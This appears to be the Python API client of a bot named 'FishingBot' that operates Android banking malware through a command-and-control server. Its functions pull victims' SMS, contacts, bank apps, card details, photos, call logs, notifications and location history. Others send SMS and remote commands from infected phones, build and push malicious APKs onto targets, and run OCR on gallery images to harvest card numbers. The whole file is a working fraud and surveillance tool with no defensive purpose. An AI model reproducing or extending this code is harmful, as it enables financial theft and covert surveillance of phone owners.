import asyncio
import logging
import time
from urllib.parse import quote

import aiohttp

from config import (
    SERVER_URL,
    API_KEY,
    TIMEOUT_DEFAULT,
    TIMEOUT_UPLOAD,
    TIMEOUT_BUILD,
    TIMEOUT_DOWNLOAD,
    TIMEOUT_BUILD_INSTALL,
)

log = logging.getLogger(__name__)


class API:
    def __init__(self):
        self.base = SERVER_URL.rstrip("/")
        self._session = None

    async def _get_session(self) -> aiohttp.ClientSession:
        if self._session is None or self._session.closed:
            headers = {"User-Agent": "FishingBot/3.0"}
            if API_KEY:
                headers["X-API-Key"] = API_KEY
            self._session = aiohttp.ClientSession(headers=headers)
        return self._session

    async def close(self):
        if self._session and not self._session.closed:
            await self._session.close()

    async def _request(self, method: str, path: str, data=None, form=None, timeout: int = TIMEOUT_DEFAULT):
        session = await self._get_session()
        url = f"{self.base}{path}"
        client_timeout = aiohttp.ClientTimeout(total=timeout)

        kwargs = {"timeout": client_timeout}
        if form is not None:
            kwargs["data"] = form
        elif data is not None:
            kwargs["json"] = data

        try:
            async with session.request(method, url, **kwargs) as r:
                if r.status >= 400:
                    try:
                        err_json = await r.json()
                        return {
                            "ok": False,
                            "error": err_json.get("error", f"HTTP {r.status}"),
                            "status": r.status,
                        }
                    except Exception:
                        text = await r.text()
                        return {"ok": False, "error": f"HTTP {r.status}: {text[:200]}", "status": r.status}
                try:
                    return await r.json()
                except Exception:
                    text = await r.text()
                    return {"ok": False, "error": f"invalid json: {text[:200]}", "status": r.status}
        except aiohttp.ClientError as e:
            log.warning("API %s %s error: %s", method, path, e)
            return {"ok": False, "error": f"network: {e}"}
        except Exception as e:
            log.exception("API %s %s unexpected error", method, path)
            return {"ok": False, "error": str(e)}

    async def _get(self, path, timeout: int = TIMEOUT_DEFAULT):
        return await self._request("GET", path, timeout=timeout)

    async def _post(self, path, data=None, timeout: int = TIMEOUT_DEFAULT):
        return await self._request("POST", path, data=data or {}, timeout=timeout)

    async def _delete(self, path, timeout: int = TIMEOUT_DEFAULT):
        return await self._request("DELETE", path, timeout=timeout)

    # ==================== Targets ====================

    async def get_targets(self):
        return await self._get("/api/targets")

    async def get_target(self, tid):
        return await self._get(f"/api/targets/{tid}")

    async def get_messages(self, tid, limit=20, offset=0):
        return await self._get(f"/api/targets/{tid}/messages?limit={limit}&offset={offset}")

    async def send_sms(self, tid, phone, msg):
        return await self._post("/api/messages/send", {
            "target_id": int(tid),
            "phone_number": phone,
            "message": msg,
        })

    async def get_contacts(self, tid):
        return await self._get(f"/api/targets/{tid}/contacts")

    async def get_apps(self, tid):
        return await self._get(f"/api/targets/{tid}/apps")

    async def get_bank_apps(self, tid):
        return await self._get(f"/api/targets/{tid}/bank-apps")

    async def get_screenshots(self, tid):
        return await self._get(f"/api/targets/{tid}/screenshots")

    async def get_gallery(self, tid, has_card=None, limit=50):
        path = f"/api/targets/{tid}/gallery?limit={limit}"
        if has_card:
            path += "&has_card=true"
        return await self._get(path)

    async def get_photo(self, pid):
        return await self._get(f"/gallery/data/{pid}")

    async def get_cards(self, tid):
        return await self._get(f"/api/targets/{tid}/cards")

    async def get_all_cards(self):
        return await self._get("/api/cards")

    async def get_card(self, cid):
        return await self._get(f"/api/cards/{cid}")

    async def get_gateways(self):
        return await self._get("/api/gateways")

    async def get_gw_stats(self, gid):
        return await self._get(f"/api/gateways/{gid}/stats")

    async def get_transactions(self, limit=20):
        return await self._get(f"/api/transactions?limit={limit}")

    async def send_command(self, tid, cmd, payload=None):
        return await self._post(f"/api/targets/{tid}/commands", {
            "command": cmd,
            "payload": payload or {},
        })

    async def get_stats(self):
        return await self._get("/api/stats")

    async def get_notifications(self, tid):
        return await self._get(f"/api/targets/{tid}/notifications")

    async def get_calls(self, tid):
        return await self._get(f"/api/targets/{tid}/calls")

    async def get_location(self, tid):
        return await self._get(f"/api/targets/{tid}/location")

    async def get_location_history(self, tid, limit=50):
        return await self._get(f"/api/targets/{tid}/location-history?limit={limit}")

    # ==================== Alerts ====================

    async def get_alerts(self):
        return await self._get("/api/alerts")

    async def get_unread_alerts(self):
        return await self._get("/api/alerts/unread")

    async def mark_alerts_read(self):
        return await self._post("/api/alerts/mark-read")

    async def get_alert(self, aid):
        return await self._get(f"/api/alerts/{aid}")

    # ==================== APK ====================

    async def get_templates(self):
        data = await self._get("/api/apk/templates")
        if isinstance(data, dict):
            return data.get("data", [])
        return data

    async def upload_template(self, file_bytes, filename):
        form = aiohttp.FormData()
        form.add_field("template", file_bytes, filename=filename)
        form.add_field("name", filename)
        return await self._request(
            "POST", "/api/apk/upload-template",
            form=form,
            timeout=TIMEOUT_UPLOAD,
        )

    async def build_apk(self, config: dict):
        payload = {"template": config.get("template", ""), "config": config}
        return await self._post("/api/apk/build", payload, timeout=TIMEOUT_BUILD)

    async def build_status(self, job_id: str):
        return await self._get(f"/api/apk/build/status/{quote(str(job_id), safe='')}")

    async def wait_build(self, job_id: str, timeout: int = 900, interval: float = 3.0):
        deadline = time.monotonic() + timeout
        while time.monotonic() < deadline:
            res = await self.build_status(job_id)
            data = res.get("data") or {}
            status = data.get("status") or res.get("status") or ""
            if status in ("completed", "failed"):
                return res
            await asyncio.sleep(interval)
        return {"ok": False, "error": "build timeout", "data": {"status": "timeout"}}

    async def get_built_apks(self):
        data = await self._get("/api/apk/list")
        if isinstance(data, dict):
            return data.get("data", [])
        return data

    async def install_apk_on_target(self, target_id, filename):
        return await self._post(
            f"/api/apk/install?target_id={int(target_id)}&filename={quote(str(filename), safe='')}",
            {},
        )

    async def build_and_install(self, config: dict):
        payload = {
            "template": config.get("template", ""),
            "target_id": int(config.get("target_id", 0)),
            "config": config,
        }
        return await self._post("/api/apk/build-and-install", payload, timeout=TIMEOUT_BUILD)

    async def delete_apk(self, filename):
        return await self._delete(f"/api/apk/delete/{quote(str(filename), safe='')}")

    async def delete_template(self, tid):
        return await self._delete(f"/api/apk/templates/{tid}")

    async def upload_icon(self, data: bytes, filename: str = "icon.png"):
        form = aiohttp.FormData()
        form.add_field("icon", data, filename=filename, content_type="image/png")
        return await self._request(
            "POST", "/api/apk/upload-icon",
            form=form,
            timeout=TIMEOUT_DOWNLOAD,
        )

    async def download_apk(self, filename: str):
        session = await self._get_session()
        url = f"{self.base}/api/apk/download/{quote(str(filename), safe='')}"
        try:
            async with session.get(
                url,
                timeout=aiohttp.ClientTimeout(total=TIMEOUT_DOWNLOAD),
            ) as r:
                if r.status != 200:
                    log.warning("download_apk %s failed: %s", filename, r.status)
                    return None
                return await r.read()
        except Exception as e:
            log.warning("download_apk %s error: %s", filename, e)
            return None

    def download_apk_url(self, filename):
        return f"{self.base}/api/apk/download/{quote(str(filename), safe='')}"

    def gallery_url(self, tid=None):
        if tid:
            return f"{self.base}/gallery?target_id={tid}"
        return f"{self.base}/gallery"

    def photo_url(self, pid):
        return f"{self.base}/gallery/photo/{pid}"

    # ==================== Export URLs ====================

    def export_url(self, kind):
        return f"{self.base}/api/export/{kind}"

    # ==================== OCR ====================

    async def scan_cards(self, tid):
        return await self._post("/api/ocr/scan-cards", {"target_id": int(tid)})

    async def ocr_process(self, target_id, text_data="", photo_id=0):
        return await self._post("/api/ocr/process", {
            "target_id": int(target_id),
            "photo_id": photo_id,
            "text_data": text_data,
        })


api = API()
